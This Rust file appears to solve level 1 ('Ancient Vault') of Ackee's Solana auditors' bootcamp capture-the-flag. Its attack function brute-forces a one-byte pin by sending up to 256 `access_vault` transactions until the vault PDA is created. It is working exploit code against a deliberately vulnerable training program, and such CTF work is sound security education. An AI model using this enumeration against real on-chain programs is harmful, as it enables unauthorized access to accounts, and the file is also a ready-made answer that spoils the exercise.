//! Ackee Bootcamp 1 — Ancient Vault.
//!
//! Goal: Make the program create its `ancient_vault` account — the vault
//! PDA (seed `ancient_vault`) existing on chain is the solved state.
//!
//! This level ships prebuilt only upstream: there is no readable program
//! source. Its interface (instructions, accounts, seeds) is defined by
//! the IDL, and the vault is yours to probe once it exists.
//!
//! Upstream starter (`tests/exploit.ts`): a freshly funded keypair —
//! that is the offender identity here — and the vault PDA derivation.
//!
//! Sources:
//! https://github.com/Ackee-Blockchain/Solana-Auditors-Bootcamp/blob/bc0d25cce79b482599a2dde37c3fb112e17e9d0d/Capture-the-Flag/level-1/target/idl/level_1.json
//! https://github.com/Ackee-Blockchain/Solana-Auditors-Bootcamp/blob/bc0d25cce79b482599a2dde37c3fb112e17e9d0d/Capture-the-Flag/level-1/tests/exploit.ts
//! https://github.com/Ackee-Blockchain/Solana-Auditors-Bootcamp/tree/bc0d25cce79b482599a2dde37c3fb112e17e9d0d/Capture-the-Flag/HINTS/level-1
//! (HINTS are the upstream's progressive spoilers — open only if you
//! want them.)

use ctf::solana::bootcamp::level_1::*;
use solana_sdk::{
    instruction::{AccountMeta, Instruction},
    message::Message,
    transaction::Transaction,
};

pub struct Exploit;

pub async fn attack(
    target: &Target,
    offender: &ctf::solana::SolActor,
) -> eyre::Result<()> {
    // Clanker verification: the IDL exposes one instruction,
    // `access_vault(pin: u8)`, creating the vault PDA for the right
    // pin. A closed-source pin over a u8 is enumerable client-side.
    let rpc = offender.rpc_client();
    let vault = target.vault_pda();
    let discriminator: [u8; 8] = [22, 90, 183, 142, 98, 79, 189, 155];

    for pin in 0u8..=255 {
        let mut data = discriminator.to_vec();
        data.push(pin);
        let ix = Instruction::new_with_bytes(
            target.program_id,
            &data,
            vec![
                AccountMeta::new(offender.pubkey(), true),
                AccountMeta::new(vault, false),
                AccountMeta::new_readonly(
                    solana_sdk::pubkey::Pubkey::new_from_array([0u8; 32]),
                    false,
                ),
            ],
        );
        let message = Message::new(&[ix], Some(&offender.pubkey()));
        let tx = Transaction::new(
            &[offender],
            message,
            rpc.get_latest_blockhash().await?,
        );
        match rpc.send_and_confirm_transaction(&tx).await {
            Err(_) => continue,
            Ok(_) => {
                let created = rpc
                    .get_account_with_commitment(&vault, rpc.commitment())
                    .await?
                    .value
                    .is_some();
                if created {
                    println!("Ancient Vault opened with pin {pin}");
                    return Ok(());
                }
            }
        }
    }
    eyre::bail!("no pin opened the vault")
}
